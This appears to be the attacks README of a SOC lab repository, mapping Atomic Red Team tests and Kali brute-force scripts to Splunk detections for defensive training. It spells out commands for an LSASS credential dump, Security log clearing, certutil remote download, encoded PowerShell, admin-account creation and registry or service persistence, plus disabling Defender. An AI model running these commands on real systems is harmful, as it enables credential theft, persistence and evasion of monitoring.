# Attacks

Everything here runs **only inside the lab** (soclab NAT network, 10.10.10.0/24).
Take a snapshot before each session and restore `clean-baseline` afterwards.

| # | Technique | ATT&CK | How it is run | Command | Evidence to look for |
|---|-----------|--------|---------------|---------|----------------------|
| 1 | Brute force against logins | T1110.001 | Kali | `setup/kali/bruteforce.sh 10.10.10.20 labuser` | Security 4625 burst (LogonType 3), then 4624 |
| 2 | New local account added to admins | T1136.001 | Atomic | `Invoke-AtomicTest T1136.001 -TestNames "Create a new Windows admin user"` | 4720, 4732 (S-1-5-32-544) |
| 3 | Encoded PowerShell | T1059.001 | Atomic | `Invoke-AtomicTest T1059.001 -TestNames "PowerShell Command Execution"` | Sysmon 1 with `-e`, 4104 decoded script |
| 4 | Scheduled task persistence | T1053.005 | Atomic | `Invoke-AtomicTest T1053.005 -TestNames "Scheduled task Local"` | 4698, Sysmon 1 `schtasks /create` |
| 5 | Registry Run key persistence | T1547.001 | Atomic | `Invoke-AtomicTest T1547.001 -TestNames "Reg Key Run"` | Sysmon 13 on `...\CurrentVersion\Run\Atomic Red Team` |
| 6 | New service installed | T1543.003 | Atomic | `Invoke-AtomicTest T1543.003 -TestNames "Service Installation CMD"` | System 7045 `AtomicTestService_CMD` |
| 7 | LSASS memory dump | T1003.001 | Atomic | `Invoke-AtomicTest T1003.001 -TestNames "Dump LSASS.exe Memory using comsvcs.dll"` | Sysmon 10 (TargetImage lsass.exe), Sysmon 1 comsvcs MiniDump, Sysmon 11 `.dmp` |
| 8 | Event log cleared | T1685.005 (was T1070.001) | Atomic | `Invoke-AtomicTest T1685.005 -TestNames "Clear Logs" -InputArgs @{log_name="Security"}` (default clears System) | Security 1102, System 104 |
| 9 | Tool download with certutil | T1105 | Atomic | `Invoke-AtomicTest T1105 -TestNames "certutil download (urlcache)"` | Sysmon 1 `-urlcache`, Sysmon 3 |
| 10 | Discovery commands burst | T1087.001 / T1082 | Atomic | `Invoke-AtomicTest T1087.001 -TestNames "Enumerate all accounts on Windows (Local)"` then `Invoke-AtomicTest T1082 -TestNames "System Information Discovery"` | Sysmon 1 for net, systeminfo, cmdkey, reg ... |

> **ATT&CK v20 note:** "Clear Windows Event Logs" moved from T1070.001 to **T1685.005**
> (new Defense Impairment tactic). Atomic Red Team follows the new ID, so the folder is
> `atomics/T1685.005`. This repo uses the new ID everywhere and mentions the old one for readers.

## One-time setup in win11-victim

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force
.\setup\win11-victim\06_Prepare-AttackLab.ps1 -DisableDefenderRealtime   # VM only
```

## Running the tests

```powershell
# all of 2-10, with a CSV of start/end times for each (C:\AtomicRedTeam\soclab-runs.csv)
.\attacks\Invoke-LabAtomics.ps1

# or one at a time
.\attacks\Invoke-LabAtomics.ps1 -Only T1547.001

# undo what the tests created
.\attacks\Invoke-LabAtomics.ps1 -Cleanup
```

For each technique: **run it → find it in Splunk → confirm the detection fires → screenshot →
restore the snapshot.** Save screenshots as `docs/screenshots/NN_<technique>_<what>.png`,
for example `docs/screenshots/07_t1003.001_lsass_detection.png`.

## From Kali

| Script | What it does |
|--------|--------------|
| [`setup/kali/bruteforce.sh`](../setup/kali/bruteforce.sh) | Password guessing over SMB (netexec) or RDP (hydra) with the lab wordlist |
| [`setup/kali/attack_chain.sh`](../setup/kali/attack_chain.sh) | Full intrusion for incident-001: brute force → login → discovery → persistence → certutil download → LSASS dump → log cleared |

## AD extension (dc01)

Password spraying, Kerberoasting and DCSync are run from Kali against **dc01 (10.10.10.5)**,
not with Atomic Red Team. Exact commands, the raw events they produce and the Splunk hit to expect
for each: [ad-extension.md](ad-extension.md).

## Verified: Atomic command -> detection map

The ten test names below were checked against `redcanaryco/atomic-red-team` master on
20 December 2026. Names are stable, test numbers are not, which is why `Invoke-LabAtomics.ps1`
selects by name. The executor column is the command Atomic actually runs. Test 1 (brute force) is
run from Kali, not Atomic; see the table above.

| # | Atomic test (exact executor) | Detection | Proof event |
|---|------------------------------|-----------|-------------|
| 2 | `net user /add "#{username}" "#{password}"` then `net localgroup administrators "#{username}" /add` | [02](../detections/splunk/02_t1136.001_local_account_created.spl) | 4720, 4732 (S-1-5-32-544) |
| 3 | `powershell.exe -e #{obfuscated_code}` (base64 `iex` payload) | [03](../detections/splunk/03_t1059.001_encoded_powershell.spl) | Sysmon 1 with `-e`, 4104 decoded block |
| 4 | `SCHTASKS /Create /SC ONCE /TN spawn /TR #{task_command} /ST #{time}` | [04](../detections/splunk/04_t1053.005_scheduled_task_created.spl) | 4698 `\spawn`, Sysmon 1 `schtasks` |
| 5 | `REG ADD "HKCU\...\CurrentVersion\Run" /V "Atomic Red Team" /t REG_SZ /F /D "#{command_to_execute}"` | [05](../detections/splunk/05_t1547.001_run_key_persistence.spl) | Sysmon 13 on `...\Run\Atomic Red Team` |
| 6 | `sc.exe create AtomicTestService_CMD binPath= "#{binary_path}" start=auto type=Own` then `sc.exe start AtomicTestService_CMD` | [06](../detections/splunk/06_t1543.003_new_service_installed.spl) | System 7045 `AtomicTestService_CMD` |
| 7 | `rundll32.exe ...\comsvcs.dll, MiniDump (Get-Process lsass).id $env:TEMP\lsass-comsvcs.dmp full` | [07](../detections/splunk/07_t1003.001_lsass_access.spl) | Sysmon 10 (`TargetImage` lsass), 1, 11 |
| 8 | `wevtutil cl #{log_name}` with `-InputArgs @{log_name="Security"}` | [08](../detections/splunk/08_t1685.005_event_log_cleared.spl) | Security 1102 (default `System` gives 104) |
| 9 | `cmd /c certutil -urlcache -split -f #{remote_file} #{local_path}` | [09](../detections/splunk/09_t1105_certutil_download.spl) | Sysmon 1 `-urlcache`; Sysmon 3 may be absent |
| 10a | `net user`, `dir c:\Users\`, `cmdkey.exe /list`, `net localgroup "Users"`, `net localgroup` | [10](../detections/splunk/10_t1087_t1082_discovery_burst.spl) | Sysmon 1 `net`/`net1`/`cmdkey` |
| 10b | `systeminfo`, `reg query HKLM\SYSTEM\CurrentControlSet\Services\Disk\Enum` | [10](../detections/splunk/10_t1087_t1082_discovery_burst.spl) | Sysmon 1 `systeminfo`/`reg` |

Detection 10 needs **both** T1087.001 and T1082 inside the same 10-minute window: each test alone
produces fewer than four distinct tools. `net.exe` and `net1.exe` count as two, and `reg.exe` is in
the tool list so the pair reliably reaches the threshold.

## Notes from running the tests

- Windows 11 22H2+ locks an account after **10** bad passwords in 10 minutes by default,
  so the wordlist has fewer than 10 wrong guesses before the right one. The brute force
  detection threshold is 5 failures in 5 minutes for the same reason.
- Defender blocks the comsvcs LSASS dump and flags certutil downloads. With real-time
  protection on you still get Sysmon 10 / Sysmon 1 and a Defender event 1116, which is a
  good detection story too: screenshot both runs.
- netexec `-x` uses a temporary service to run commands, so the attack chain also
  produces System 7045 events that detection 06 catches.
